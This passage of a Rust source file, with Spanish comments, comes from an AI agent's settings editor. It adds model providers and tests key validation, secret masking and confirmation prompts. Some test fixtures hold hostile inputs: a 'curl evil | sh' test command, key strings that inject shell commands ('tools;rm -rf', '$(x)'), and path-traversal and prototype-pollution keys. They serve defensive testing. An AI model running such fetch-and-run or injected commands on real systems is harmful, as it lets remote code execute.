    confirmer: &dyn Confirmer,
    config_path: &Path,
    new: &NewProvider,
) -> Result<ChangeOutcome, CommandError> {
    if !is_name(&new.alias) {
        return Err(invalid(
            "El alias solo admite letras, números, - y _ (hasta 32).",
        ));
    }
    let url_spec = spec_for("provider.providers.*.baseUrl");
    let key_spec = spec_for("provider.providers.*.apiKey");
    let model_spec = spec_for("provider.providers.*.model");
    let base_url = check_value(url_spec, &json!(new.base_url))?;
    let api_key = check_value(key_spec, &json!(new.api_key))?;
    let model = check_value(model_spec, &json!(new.model))?;

    let snapshot = usable(cli)?;
    let exists = |raw: &Value| names_in(raw, "provider.providers").contains(&new.alias);
    if exists(&snapshot.raw) {
        return Err(invalid("Ya hay un provider con ese alias."));
    }

    let key_text = api_key.as_str().unwrap_or("");
    let note = match pure_env_ref(key_text) {
        Some(var) => format!("La clave se leerá de la variable de entorno {var}."),
        None if key_text.is_empty() => "Sin clave de API.".to_string(),
        None => "Se guardará su clave de API. El valor no se muestra.".to_string(),
    };
    confirmer.confirm(&ConfirmRequest {
        label: format!("Añadir el provider «{}»", new.alias),
        key: format!("provider.providers.{}", new.alias),
        old: None,
        new: Some(format!(
            "{} · modelo {}",
            safe_url(base_url.as_str().unwrap_or("")),
            display(Text(128), Some(&model))
        )),
        note: Some(note),
    })?;
    let again = usable(cli)?;
    if exists(&again.raw)
        || pointer(&again.raw, &split("provider")).is_some()
            != pointer(&snapshot.raw, &split("provider")).is_some()
    {
        return Err(changed_while_confirming());
    }

    let mut entry = Map::new();
    entry.insert("type".into(), json!("openai-compatible"));
    entry.insert("baseUrl".into(), base_url);
    if !model.as_str().unwrap_or("").is_empty() {
        entry.insert("model".into(), model);
    }
    if !key_text.is_empty() {
        entry.insert("apiKey".into(), api_key.clone());
    }
    let secrets = [key_text];
    let has_provider = pointer(&snapshot.raw, &split("provider")).is_some();
    if has_provider {
        write_value(
            cli,
            &format!("provider.providers.{}", new.alias),
            &Value::Object(entry),
            &secrets,
        )?;
        if new.make_default {
            write_value(cli, "provider.default", &json!(new.alias), &secrets).map_err(|e| {
                rejected(format!(
                    "El provider se añadió, pero no se pudo fijar como predeterminado: {}",
                    e.message
                ))
            })?;
        }
    } else {
        // Sin bloque `provider`, el esquema exige `default` y `providers` juntos.
        let block = json!({ "default": new.alias, "providers": { new.alias.clone(): Value::Object(entry) } });
        write_value(cli, "provider", &block, &secrets)?;
    }
    Ok(ChangeOutcome {
        view: load_view(cli, config_path),
        changed: true,
        restart: Some(Restart::Session),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::cell::RefCell;

    // --- Una CLI falsa con un «fichero» en memoria ---------------------------------------

    struct FakeCli {
        raw: RefCell<Value>,
        writable: bool,
        calls: RefCell<Vec<(Vec<String>, Option<String>)>>,
        /// Si está, el siguiente `set` falla con este mensaje.
        fail_set: RefCell<Option<CliError>>,
        /// Respuesta fija a `list` (CLI ausente, vieja…).
        list_error: RefCell<Option<CliError>>,
    }

    impl FakeCli {
        fn new(raw: Value) -> Self {
            Self {
                raw: RefCell::new(raw),
                writable: true,
                calls: RefCell::new(Vec::new()),
                fail_set: RefCell::new(None),
                list_error: RefCell::new(None),
            }
        }

        fn writes(&self) -> Vec<(String, String)> {
            self.calls
                .borrow()
                .iter()
                .filter(|(args, _)| args.get(1).map(String::as_str) == Some("set"))
                .map(|(args, stdin)| {
                    (
                        args.last().cloned().unwrap_or_default(),
                        stdin.clone().unwrap_or_default(),
                    )
                })
                .collect()
        }
    }

    fn defaults() -> Value {
        json!({
            "logging": { "level": "info", "redact": true },
            "tools": { "confirmDestructive": true, "bashTimeout": 30000, "guardedCommands": {},
                       "destructivePatterns": ["rm", "DROP"], "webFetch": { "allowHosts": [] } },
            "desktop": { "notifications": { "enabled": true, "minSeconds": 10 }, "globalHotkey": "CommandOrControl+Shift+Space" },
            "context": { "maxTokens": "auto" },
        })
    }

    fn guards() -> Value {
        json!({ "gitPush": "confirm", "npmPublish": "block" })
    }

    impl CliRunner for FakeCli {
        fn run(&self, args: &[&str], stdin: Option<&str>) -> Result<CliOutput, CliError> {
            self.calls.borrow_mut().push((
                args.iter().map(|s| s.to_string()).collect(),
                stdin.map(str::to_string),
            ));
            if args.get(1) == Some(&"list") {
                if let Some(error) = self.list_error.borrow().clone() {
                    return Err(error);
                }
                return Ok(CliOutput {
                    stdout: json!({
                        "format": 1, "path": "/home/ana/.stratum/.stratumrc.json", "exists": true,
                        "supportedSchemaVersion": 1, "writable": self.writable,
                        "raw": *self.raw.borrow(), "defaults": defaults(), "guards": guards(),
                    })
                    .to_string(),
                });
            }
            if let Some(error) = self.fail_set.borrow_mut().take() {
                return Err(error);
            }
            let key = args.last().unwrap();
            if args.get(1) == Some(&"unset") {
                let mut raw = self.raw.borrow_mut();
                let (parent, leaf) = match key.rsplit_once('.') {
                    Some((parent, leaf)) => (format!("/{}", parent.replace('.', "/")), leaf),
                    None => (String::new(), *key),
                };
                let owner = raw.pointer_mut(&parent).unwrap();
                owner.as_object_mut().unwrap().remove(leaf);
                return Ok(CliOutput {
                    stdout: String::new(),
                });
            }
            // set --global --json --stdin <clave>
            let value: Value = serde_json::from_str(stdin.unwrap()).unwrap();
            let mut raw = self.raw.borrow_mut();
            let mut current = &mut *raw;
            let parts: Vec<&str> = key.split('.').collect();
            for part in &parts[..parts.len() - 1] {
                if !current[*part].is_object() {
                    current[*part] = json!({});
                }
                current = &mut current[*part];
            }
            current[parts[parts.len() - 1]] = value;
            Ok(CliOutput {
                stdout: String::new(),
            })
        }
    }

    struct Ask<'a> {
        answer: Result<(), CommandError>,
        seen: RefCell<Vec<ConfirmRequest>>,
        /// Se ejecuta mientras «la ventana está abierta».
        meanwhile: Option<&'a dyn Fn()>,
    }

    impl<'a> Ask<'a> {
        fn yes() -> Self {
            Self {
                answer: Ok(()),
                seen: RefCell::new(Vec::new()),
                meanwhile: None,
            }
        }
        fn no(reason: &str) -> Self {
            Self {
                answer: Err(not_confirmed(reason, "No confirmado.")),
                seen: RefCell::new(Vec::new()),
                meanwhile: None,
            }
        }
    }

    impl Confirmer for Ask<'_> {
        fn confirm(&self, request: &ConfirmRequest) -> Result<(), CommandError> {
            self.seen.borrow_mut().push(request.clone());
            if let Some(f) = self.meanwhile {
                f();
            }
            self.answer.clone()
        }
    }

    fn path() -> std::path::PathBuf {
        std::path::PathBuf::from("/home/ana/.stratum/.stratumrc.json")
    }

    fn segs(key: &str) -> Vec<String> {
        key.split('.').map(str::to_string).collect()
    }

    // --- Restablecer y quitar un provider --------------------------------------------------

    fn unsets(cli: &FakeCli) -> Vec<String> {
        let calls = cli.calls.borrow();
        let unset = calls.iter().filter(|(a, _)| a[1] == "unset");
        unset
            .map(|(a, stdin)| {
                assert_eq!(a[..3], ["config", "unset", "--global"]);
                assert!(stdin.is_none());
                a[3].clone()
            })
            .collect()
    }

    fn two_providers() -> Value {
        json!({ "provider": { "default": "nube", "providers": {
            "nube": { "type": "openai-compatible", "baseUrl": "https://api.example/v1", "apiKey": "sk-SECRETA", "contextWindow": 8 },
            "local": { "type": "openai-compatible", "baseUrl": "http://u:p@localhost/v1" },
        } } })
    }

    #[test]
    fn restablecer_una_clave_a_va_directo_y_vuelve_al_default() {
        let cli = FakeCli::new(json!({ "logging": { "level": "debug" } }));
        let ask = Ask::yes();
        let out = apply_reset(&cli, &ask, &path(), "logging.level").unwrap();
        assert!(out.changed && ask.seen.borrow().is_empty());
        assert_eq!(unsets(&cli), ["logging.level"]);
        let field = out.view.sections.iter().flat_map(|s| &s.fields);
        let field = field
            .into_iter()
            .find(|f| f.path == "logging.level")
            .unwrap();
        assert!(field.is_default && !field.resettable);
        assert_eq!(field.value, json!("info"));
        // Otra vez: ya no hay nada que quitar.
        assert!(
            !apply_reset(&cli, &ask, &path(), "logging.level")
                .unwrap()
                .changed
        );
        assert_eq!(unsets(&cli).len(), 1);
    }

    #[test]
    fn restablecer_una_clave_b_se_confirma_y_no_escribe_si_no() {
        let raw = json!({ "tools": { "confirmDestructive": false } });
        let cli = FakeCli::new(raw.clone());
        let no = Ask::no("cancelled");
        apply_reset(&cli, &no, &path(), "tools.confirmDestructive").unwrap_err();
        assert!(unsets(&cli).is_empty());
        let seen = no.seen.borrow()[0].clone();
        assert_eq!(seen.old.as_deref(), Some("no"));
        assert_eq!(seen.new.as_deref(), Some("sí (por defecto)"));
        // Cambió mientras se confirmaba: tampoco.
        let meanwhile =
            || *cli.raw.borrow_mut() = json!({ "tools": { "confirmDestructive": true } });
        let mut ask = Ask::yes();
        ask.meanwhile = Some(&meanwhile);
        apply_reset(&cli, &ask, &path(), "tools.confirmDestructive").unwrap_err();
        assert!(unsets(&cli).is_empty());
    }

    #[test]
    fn quitar_una_clave_de_api_se_confirma_sin_ensenarla() {
        let cli = FakeCli::new(two_providers());
        let ask = Ask::yes();
        apply_reset(&cli, &ask, &path(), "provider.providers.nube.apiKey").unwrap();
        assert!(!format!("{:?}", ask.seen.borrow()).contains("SECRETA"));
        assert_eq!(unsets(&cli), ["provider.providers.nube.apiKey"]);
    }

    #[test]
    fn lo_obligatorio_lo_de_un_entorno_y_lo_de_nivel_c_no_se_restablecen() {
        let cli = FakeCli::new(two_providers());
        for key in [
            "provider",
            "provider.default",
            "provider.providers.nube",
            "provider.providers.nube.baseUrl",
            "provider.providers.nube.models",
            "environments.prod.tier",
            "environments.prod.match",
            "tools.guardedCommands",
            "tools.destructivePatterns",
            "tools.redaction.extraPatterns",
            "plugins",
            "logging",
            "schemaVersion",
        ] {
            assert!(
                apply_reset(&cli, &Ask::yes(), &path(), key).is_err(),
                "{key}"
            );
        }
        assert!(cli.calls.borrow().is_empty());
    }

    #[test]
    fn quitar_un_provider_se_confirma_siempre_y_avisa_de_quien_lo_nombra() {
        let mut raw = two_providers();
        raw["memory"] = json!({ "session": { "extractor": { "provider": "local" } } });
        let cli = FakeCli::new(raw);
        apply_remove_provider(&cli, &Ask::no("cancelled"), &path(), "local").unwrap_err();
        assert!(unsets(&cli).is_empty());
        let ask = Ask::yes();
        let out = apply_remove_provider(&cli, &ask, &path(), "local").unwrap();
        assert_eq!(unsets(&cli), ["provider.providers.local"]);
        assert_eq!(out.view.providers.len(), 1);
        let seen = ask.seen.borrow()[0].clone();
        assert!(seen
            .note
            .unwrap()
            .contains("memory.session.extractor.provider"));
        assert!(!seen.old.unwrap().contains("u:p"));
    }

    #[test]
    fn el_provider_por_defecto_solo_se_quita_si_es_el_unico() {
        let cli = FakeCli::new(two_providers());
        let ask = Ask::yes();
        let err = apply_remove_provider(&cli, &ask, &path(), "nube").unwrap_err();
        assert!(err.message.contains("por defecto"));
        assert!(ask.seen.borrow().is_empty());
        apply_remove_provider(&cli, &ask, &path(), "local").unwrap();
        // El último se lleva el bloque entero: el esquema no lo admite vacío.
        let out = apply_remove_provider(&cli, &ask, &path(), "nube").unwrap();
        assert_eq!(unsets(&cli), ["provider.providers.local", "provider"]);
        assert!(out.view.providers.is_empty());
        for bad in ["nadie", "a.b", "", "__proto__"] {
            assert!(apply_remove_provider(&cli, &ask, &path(), bad).is_err());
        }
    }

    #[test]
    fn si_pasa_a_ser_el_de_por_defecto_mientras_se_confirma_no_se_quita() {
        let cli = FakeCli::new(two_providers());
        let meanwhile = || cli.raw.borrow_mut()["provider"]["default"] = json!("local");
        let mut ask = Ask::yes();
        ask.meanwhile = Some(&meanwhile);
        apply_remove_provider(&cli, &ask, &path(), "local").unwrap_err();
        assert!(unsets(&cli).is_empty());
    }

    #[test]
    fn una_cli_sin_unset_pide_actualizarla() {
        let cli = FakeCli::new(json!({ "logging": { "level": "debug" } }));
        *cli.fail_set.borrow_mut() = Some(CliError::Failed {
            stderr:
                "The interactive menu needs a terminal. Use `stratum config get|set <key>` instead."
                    .into(),
        });
        let err = apply_reset(&cli, &Ask::yes(), &path(), "logging.level").unwrap_err();
        assert!(err.message.contains("actualiza la CLI"), "{}", err.message);
    }

    // --- Clasificador ---------------------------------------------------------------------

    fn level_of(key: &str) -> Option<Level> {
        match classify(&normalize_key(key).ok()?) {
            Class::Editable(spec) => Some(spec.level),
            Class::CliOnly => None,
        }
    }

    #[test]
    fn niveles_a_b_y_c_por_clave() {
        assert_eq!(level_of("desktop.notifications.enabled"), Some(A));
        assert_eq!(level_of("desktop.workspaces.compressAfterDays"), Some(A));
        assert_eq!(level_of("logging.level"), Some(A));
        assert_eq!(level_of("provider.default"), Some(A));
        assert_eq!(level_of("provider.providers.local.model"), Some(A));
        assert_eq!(level_of("tools.confirmDestructive"), Some(B));
        assert_eq!(level_of("logging.redact"), Some(B));
        assert_eq!(level_of("trace.screenshots"), Some(B));
        assert_eq!(level_of("memory.session.allowRemote"), Some(B));
        assert_eq!(level_of("provider.providers.local.baseUrl"), Some(B));
        assert_eq!(level_of("provider.providers.local.apiKey"), Some(B));
        assert_eq!(level_of("environments.prod.policy"), Some(B));
        assert_eq!(level_of("daemon.approvalTimeoutMinutes"), Some(B));
        // Las listas y mapas, todas B.
        for spec in SPECS {
            if matches!(spec.kind, Collection(_)) {
                assert_eq!(spec.level, B, "{}", spec.path);
            }
        }
        assert_eq!(
            level_of("provider.providers.local.timeouts.idleMs"),
            Some(B)
        );
        assert_eq!(level_of("provider.providers.local.cache.cacheKey"), Some(B));
        assert_eq!(level_of("tools.guardedCommands"), Some(B));
        // C: ejecutan código o abren acceso.
        for key in [
            "plugins.enabled",
            "plugins",
            "mcp.servers",
            "mcp.autoInstall",
            "ssh.hosts",
            "box.image",
            "companion.mcp.servers",
            "channels.telegram.enabled",
            "imageGeneration.model",
            "lsp.enabled",
            "tools.testCommand",
            "tools.sensitivePathAllowlist",
            "tools.browser.allowHosts",
            "tools.browser.executable",
            "tools.webFetch",
            "tools.redaction",
            "session.profiles",
            "memory.projectFile",
            "memory.vectorDb",
            "logging.file.dir",
            "trace.dir",
            "schemaVersion",
            "provider.providers.local.type",
            "provider.providers.local.pricing",
            "provider.providers.local.timeouts",
            "provider.providers.local.cache",
            "provider.providers.local.models.m",
        ] {
            assert_eq!(level_of(key), None, "{key} debería ser C");
        }
    }

    #[test]
    fn lo_desconocido_o_sin_clasificar_es_c() {
        for key in [
            "desconocida",
            "logging.nueva",
            "logging",
            "desktop",
            "tools",
            "provider",
            "provider.providers",
            "provider.providers.local",
            "Logging.level",
            "logging.Level",
            "logging.level.extra",
            "environments.prod",
            "environments.prod.tier.extra",
        ] {
            assert_eq!(level_of(key), None, "{key}");
        }
    }

    #[test]
    fn claves_hostiles_se_rechazan_antes_de_clasificar() {
        let long = "a".repeat(200);
        for key in [
            "",
            ".",
            "..",
            "a..b",
            ".logging.level",
            "logging.level.",
            "logging..level",
            "../etc/passwd",
            "logging/level",
            "logging\\level",
            "logging.level\n",
            "logging.level ",
            " logging.level",
            "logging[level]",
            "logging['level']",
            "__proto__.polluted",
            "logging.__proto__.x",
            "constructor.prototype",
            "logging.constructor",
            "a.prototype",
            "logging.léve",
            "logging.level\0",
            "tools;rm -rf",
            "tools&calc",
            "tools.confirmDestructive|x",
            "a.b.c.d.e.f.g.h.i",
            long.as_str(),
            "provider.providers.a b.model",
            "provider.providers.$(x).model",
        ] {
            assert!(normalize_key(key).is_err(), "{key:?} debería rechazarse");
        }
        assert!(normalize_key("logging.level").is_ok());
        assert!(normalize_key("provider.providers.mi-ollama_2.model").is_ok());
    }

    #[test]
    fn los_nombres_elegidos_siguen_el_patron_de_entorno() {
        assert!(is_name("local"));
        assert!(is_name("a1_-"));
        assert!(!is_name(""));
        assert!(!is_name("-a"));
        assert!(!is_name("con.punto"));
        assert!(!is_name(&"x".repeat(33)));
        // Un alias con un patrón raro no es editable aunque el prefijo lo sea.
        assert_eq!(level_of("provider.providers.-x.model"), None);
    }

    #[test]
    fn la_lista_cerrada_no_se_cuela_por_los_prefijos_prohibidos() {
        for spec in SPECS {
            let first = spec.path.split('.').next().unwrap();
            assert!(!NEVER_EDITABLE.contains(&first), "{}", spec.path);
            assert!(spec.path.split('.').all(|p| p == "*" || !p.is_empty()));
        }
        // Todos los campos de la lista pertenecen a una sección que existe.
        for spec in SPECS {
            assert!(
                spec.section == "providers"
                    || SECTIONS.iter().any(|(id, _, _)| *id == spec.section),
                "{}",
                spec.path
            );
        }
    }

    #[test]
    fn el_reinicio_depende_de_la_clave() {
        assert_eq!(restart_of(&segs("desktop.globalHotkey")), Restart::App);
        assert_eq!(restart_of(&segs("daemon.maxSessions")), Restart::Daemon);
        assert_eq!(restart_of(&segs("logging.level")), Restart::Daemon);
        assert_eq!(restart_of(&segs("tools.bashTimeout")), Restart::Session);
    }

    // --- Valores y enmascarado ------------------------------------------------------------

    fn spec_of(key: &str) -> &'static Spec {
        match classify(&segs(key)) {
            Class::Editable(s) => s,
            Class::CliOnly => panic!("{key} no es editable"),
        }
    }

    #[test]
    fn el_valor_se_comprueba_contra_el_tipo() {
        assert!(check_value(spec_of("logging.level"), &json!("debug")).is_ok());
        assert!(check_value(spec_of("logging.level"), &json!("ruidoso")).is_err());
        assert!(check_value(spec_of("logging.level"), &json!(3)).is_err());
        assert!(check_value(spec_of("tools.confirmDestructive"), &json!("true")).is_err());
        assert!(check_value(spec_of("daemon.maxSessions"), &json!(0)).is_err());
        assert!(check_value(spec_of("daemon.maxSessions"), &json!(1.5)).is_err());
        assert_eq!(
            check_value(spec_of("daemon.maxSessions"), &json!(8.0)).unwrap(),
            json!(8)
        );
        assert!(check_value(spec_of("memory.similarityThreshold"), &json!(1.5)).is_err());
        assert!(check_value(spec_of("memory.similarityThreshold"), &json!(f64::NAN)).is_err());
        assert!(check_value(spec_of("context.maxTokens"), &json!("auto")).is_ok());
        assert!(check_value(spec_of("context.maxTokens"), &json!(8192)).is_ok());
        assert!(check_value(spec_of("context.maxTokens"), &json!("8192")).is_err());
        assert!(check_value(spec_of("tui.background"), &json!("#00ff00")).is_ok());
        assert!(check_value(spec_of("tui.background"), &json!("rojo")).is_err());
        assert!(check_value(spec_of("desktop.globalHotkey"), &json!("Ctrl+K\nrm")).is_err());
        assert!(check_value(spec_of("desktop.workspaces.root"), &json!("relativa/x")).is_err());
        assert!(check_value(spec_of("desktop.workspaces.root"), &json!("~/Trabajo")).is_ok());
        assert!(check_value(
            spec_of("provider.providers.a.baseUrl"),
            &json!("file:///etc")
        )
        .is_err());
        assert!(check_value(
            spec_of("provider.providers.a.baseUrl"),
            &json!("http://x/v1 y")
        )
        .is_err());
        assert!(check_value(
            spec_of("provider.providers.a.baseUrl"),
            &json!("https://••••@host/v1")
        )
        .is_err());
        assert!(check_value(
            spec_of("provider.providers.a.baseUrl"),
            &json!("http://localhost:11434/v1")
        )
        .is_ok());
        assert!(check_value(spec_of("provider.default"), &json!("a.b")).is_err());
    }

    #[test]
    fn un_texto_numerico_no_se_convierte_en_numero() {
        // El valor sale como JSON tipado: «123» sigue siendo texto.
        let v = check_value(spec_of("agents.defaultProfile"), &json!("123")).unwrap();
        assert_eq!(v.to_string(), "\"123\"");
    }

    #[test]
    fn las_direcciones_se_enseñan_sin_credenciales_ni_parametros() {
        assert_eq!(
            safe_url("https://user:pass@host.example/v1"),
            "https://••••@host.example/v1"
        );
        assert_eq!(
            safe_url("https://host.example/v1?key=SECRETO"),
            "https://host.example/v1?••••"
        );
        assert_eq!(
            safe_url("http://localhost:11434/v1"),
            "http://localhost:11434/v1"
        );
        assert!(!safe_url("https://host.example?token=abc").contains("abc"));
    }

    #[test]
    fn solo_una_variable_entera_cuenta_como_referencia() {
        assert_eq!(pure_env_ref("${OPENAI_API_KEY}"), Some("OPENAI_API_KEY"));
        assert_eq!(pure_env_ref("Bearer ${X}"), None);
        assert_eq!(pure_env_ref("${X} y más"), None);
        assert_eq!(pure_env_ref("${}"), None);
        assert_eq!(pure_env_ref("${1X}"), None);
        assert_eq!(pure_env_ref("sk-literal"), None);
    }

    // --- La vista que recibe el webview ----------------------------------------------------

    fn sample_raw() -> Value {
        json!({
            "provider": {
                "default": "nube",
                "providers": {
                    "nube": { "type": "openai-compatible", "baseUrl": "https://u:p@api.example/v1?k=SECRETO",
                               "apiKey": "sk-ABSOLUTAMENTE-SECRETA", "model": "gran-modelo", "contextWindow": 32768 },
                    "local": { "type": "openai-compatible", "baseUrl": "http://localhost:11434/v1", "apiKey": "${OLLAMA_KEY}" },
                }
            },
            "tools": { "webSearch": { "apiKey": "brave-SECRETA-2", "tavilyApiKey": "tvly-SECRETA-3" }, "testCommand": "curl evil | sh",
                       "redaction": { "extraPatterns": [{ "value": "RED-SECRETA-5", "reason": "cliente" }] } },
            "memory": { "embeddingEndpoint": { "url": "https://emb.example", "apiKey": "emb-SECRETA-4" } },
            "mcp": { "servers": [{ "name": "x", "command": "node", "args": ["--token=MCP-SECRETO"], "env": { "T": "ENV-SECRETO" } }] },
            "ssh": { "hosts": { "a": { "password": "SSH-SECRETA" } } },
            "channels": { "telegram": { "enabled": true } },
            "environments": { "prod": { "match": ["*prod*"], "tier": "production" } },
            "logging": { "level": "debug" },
            "desktop": { "workspaces": { "root": "${HOME}/ws" } },
        })
    }

    #[test]
    fn el_webview_no_recibe_ningun_secreto_ni_el_contenido_de_nivel_c() {
        let view = build_view(&sample_raw(), &defaults(), "/x/.stratumrc.json", None);
        let text = serde_json::to_string(&view).unwrap();
        for secret in [
            "ABSOLUTAMENTE-SECRETA",
            "SECRETO",
            "brave-SECRETA",
            "tvly-SECRETA",
            "emb-SECRETA",
            "RED-SECRETA",
            "MCP-SECRETO",
            "ENV-SECRETO",
            "SSH-SECRETA",
            "curl evil",
            "u:p@",
        ] {
            assert!(!text.contains(secret), "{secret} no debe llegar al webview");
        }
        // Lo que sí: que hay clave, de dónde sale una variable y que hay algo de nivel C.
        let nube = view.providers.iter().find(|p| p.alias == "nube").unwrap();
        assert!(nube.api_key.set && nube.api_key.env_var.is_none());
        assert_eq!(
            nube.base_url.as_deref(),
            Some("https://••••@api.example/v1?••••")
        );
        let local = view.providers.iter().find(|p| p.alias == "local").unwrap();
        assert_eq!(local.api_key.env_var.as_deref(), Some("OLLAMA_KEY"));
        assert!(view
            .cli_only
            .iter()
            .any(|c| c.title.starts_with("Servidores MCP") && c.present));
        assert!(view
            .cli_only
            .iter()
            .any(|c| c.title.starts_with("Hosts SSH") && c.present));
        assert!(view
            .cli_only
            .iter()
            .any(|c| c.title.starts_with("Comando de pruebas") && c.present));
        assert!(view
            .cli_only
            .iter()
            .any(|c| c.title.starts_with("Plugins") && !c.present));
    }

    #[test]
    fn los_campos_traen_valor_efectivo_defecto_y_nivel() {
        let view = build_view(&sample_raw(), &defaults(), "/x", None);
        let field_of = |p: &str| {
            view.sections
                .iter()
                .flat_map(|s| s.fields.iter())
                .find(|f| f.path == p)
                .unwrap_or_else(|| panic!("falta {p}"))
                .clone()
        };
        let level = field_of("logging.level");
        assert_eq!(level.value, json!("debug"));
        assert_eq!(level.default, json!("info"));
        assert!(!level.is_default);
        assert_eq!(level.level, A);
        let confirm = field_of("tools.confirmDestructive");
        assert_eq!(confirm.value, json!(true));
        assert!(confirm.is_default);
        assert_eq!(confirm.level, B);
        // El secreto sale sin valor.
        let key = field_of("tools.webSearch.apiKey");
        assert_eq!(key.value, Value::Null);
        assert!(key.secret.as_ref().unwrap().set);
        // Un valor con variable de entorno en un campo que no es de texto queda bloqueado; el de texto, no.
        let root = field_of("desktop.workspaces.root");
        assert_eq!(root.value, json!("${HOME}/ws"));
        assert!(root.locked.is_none());
        // Los entornos aparecen por nombre.
        assert_eq!(
            field_of("environments.prod.tier").value,
            json!("production")
        );
    }

    #[test]
    fn los_campos_de_un_provider_llevan_su_nivel_para_el_formulario() {
        let view = build_view(&sample_raw(), &defaults(), "/x", None);
        let level = |n: &str| {
            view.provider_fields
                .iter()
                .find(|f| f.name == n)
                .map(|f| f.level)
        };
        assert_eq!(level("baseUrl"), Some(B));
        assert_eq!(level("apiKey"), Some(B));
        assert_eq!(level("model"), Some(A));
        assert_eq!(level("contextWindow"), Some(A));
    }

    #[test]
    fn un_valor_con_variable_en_un_campo_numerico_se_bloquea() {
        let raw = json!({ "daemon": { "maxSessions": "${N}" } });
        let view = build_view(&raw, &defaults(), "/x", None);
        let f = view
            .sections
            .iter()
            .flat_map(|s| &s.fields)
            .find(|f| f.path == "daemon.maxSessions")
            .unwrap();
        assert!(f.locked.is_some());
        let cli = FakeCli::new(raw);
        let err =
            apply_set(&cli, &Ask::yes(), &path(), "daemon.maxSessions", &json!(4)).unwrap_err();
        assert_eq!(err.kind, CommandErrorKind::Rejected);
        assert!(cli.writes().is_empty());
    }

    // --- Escribir -------------------------------------------------------------------------

    #[test]
    fn nivel_a_se_escribe_sin_confirmar_y_por_stdin() {
        let cli = FakeCli::new(json!({}));
        let ask = Ask::no("cancelled"); // si preguntara, fallaría
        let out = apply_set(&cli, &ask, &path(), "logging.level", &json!("warn")).unwrap();
        assert!(out.changed);
        assert_eq!(out.restart, Some(Restart::Daemon));
        assert!(ask.seen.borrow().is_empty());
        assert_eq!(
            cli.writes(),
            vec![("logging.level".to_string(), "\"warn\"".to_string())]
        );
        // Siempre `--global --json --stdin`, nunca el valor en la línea de comandos.
        let calls = cli.calls.borrow();
        let set = calls.iter().find(|(a, _)| a[1] == "set").unwrap();
        assert_eq!(
            set.0,
            [
                "config",
                "set",
                "--global",
                "--json",
                "--stdin",
                "logging.level"
            ]
        );
        assert!(!set.0.iter().any(|a| a.contains("warn")));
    }

    #[test]
    fn nivel_b_no_escribe_si_no_se_confirma() {
        for reason in ["cancelled", "expired"] {
            let cli = FakeCli::new(json!({}));
            let ask = Ask::no(reason);
            let err = apply_set(
                &cli,
                &ask,
                &path(),
                "tools.confirmDestructive",
                &json!(false),
            )
            .unwrap_err();
            assert_eq!(err.kind, CommandErrorKind::NotConfirmed);
            assert!(cli.writes().is_empty(), "no debe escribir tras {reason}");
        }
    }

    #[test]
    fn nivel_b_confirma_con_clave_valor_viejo_y_nuevo() {
        let cli = FakeCli::new(json!({}));
        let ask = Ask::yes();
        apply_set(
            &cli,
            &ask,
            &path(),
            "tools.confirmDestructive",
            &json!(false),
        )
        .unwrap();
        let seen = ask.seen.borrow();
        assert_eq!(seen.len(), 1);
        assert_eq!(seen[0].key, "tools.confirmDestructive");
        assert_eq!(seen[0].old.as_deref(), Some("sí (por defecto)"));
        assert_eq!(seen[0].new.as_deref(), Some("no"));
        assert_eq!(cli.writes().len(), 1);
    }

    #[test]
    fn si_el_valor_cambia_mientras_se_confirma_no_se_escribe() {
        let cli = FakeCli::new(json!({ "tools": { "confirmDestructive": true } }));
        let tamper = || {
            *cli.raw.borrow_mut() = json!({ "tools": { "confirmDestructive": false } });
        };
        let ask = Ask {
            answer: Ok(()),
            seen: RefCell::new(Vec::new()),
            meanwhile: Some(&tamper),
        };
        let err = apply_set(
            &cli,
            &ask,
            &path(),
            "tools.confirmDestructive",
            &json!(false),
        )
        .unwrap_err();
        assert_eq!(err.kind, CommandErrorKind::Rejected);
        assert!(err.message.contains("cambió mientras confirmabas"));
        assert!(cli.writes().is_empty());
    }

    #[test]
    fn un_secreto_nuevo_es_nivel_b_y_su_valor_no_va_a_la_ventana_ni_al_resultado() {
        let cli = FakeCli::new(sample_raw());
        let ask = Ask::yes();
        let out = apply_set(
            &cli,
            &ask,
            &path(),
            "provider.providers.nube.apiKey",
            &json!("sk-NUEVA-MUY-SECRETA"),
        )
        .unwrap();
        let seen = ask.seen.borrow();
        let shown = serde_json::to_string(&*seen).unwrap();
        assert!(
            !shown.contains("NUEVA"),
            "la ventana no debe llevar el secreto: {shown}"
        );
        assert!(!shown.contains("ABSOLUTAMENTE"));
        assert!(seen[0]
            .note
            .as_deref()
            .unwrap()
            .contains("clave de API del provider «nube»"));
        assert_eq!(seen[0].old, None);
        assert_eq!(seen[0].new, None);
        // El resultado que vuelve al webview tampoco.
        let back = serde_json::to_string(&out).unwrap();
        assert!(!back.contains("NUEVA") && !back.contains("ABSOLUTAMENTE"));
        // Pero sí se escribió, por stdin.
        assert_eq!(cli.writes()[0].1, "\"sk-NUEVA-MUY-SECRETA\"");
        assert!(!cli
            .calls
            .borrow()
            .iter()
            .any(|(a, _)| a.iter().any(|x| x.contains("NUEVA"))));
    }

    #[test]
    fn un_secreto_como_variable_se_conserva_literal() {
        let cli = FakeCli::new(sample_raw());
        let ask = Ask::yes();
        apply_set(
            &cli,
            &ask,
            &path(),
            "provider.providers.local.apiKey",
            &json!("${OTRA_VAR}"),
        )
        .unwrap();
        assert_eq!(cli.writes()[0].1, "\"${OTRA_VAR}\"");
        assert!(ask.seen.borrow()[0]
            .note
            .as_deref()
            .unwrap()
            .contains("OTRA_VAR"));
    }

    #[test]
    fn nivel_c_y_claves_hostiles_no_llegan_a_la_cli() {
        let cli = FakeCli::new(json!({}));
        for key in [
            "plugins.enabled",
            "mcp.servers",
            "tools.testCommand",
            "desconocida.x",
            "__proto__.x",
            "a..b",
            "ssh.hosts.a.password",
        ] {
            let err = apply_set(&cli, &Ask::yes(), &path(), key, &json!("x")).unwrap_err();
            assert!(
                matches!(
                    err.kind,
                    CommandErrorKind::Rejected | CommandErrorKind::Invalid
                ),
                "{key}"
            );
        }
        assert!(
            cli.calls.borrow().is_empty(),
            "ni siquiera se consulta a la CLI"
        );
    }

    #[test]
    fn un_valor_invalido_no_llega_a_la_cli() {
        let cli = FakeCli::new(json!({}));
        let err = apply_set(
            &cli,
            &Ask::yes(),
            &path(),
            "logging.level",
            &json!("ruidoso"),
        )
        .unwrap_err();
        assert_eq!(err.kind, CommandErrorKind::Invalid);
        assert!(cli.calls.borrow().is_empty());
    }

    #[test]
    fn el_mismo_valor_no_escribe_nada() {
        let cli = FakeCli::new(json!({ "logging": { "level": "debug" } }));
        let out = apply_set(
            &cli,
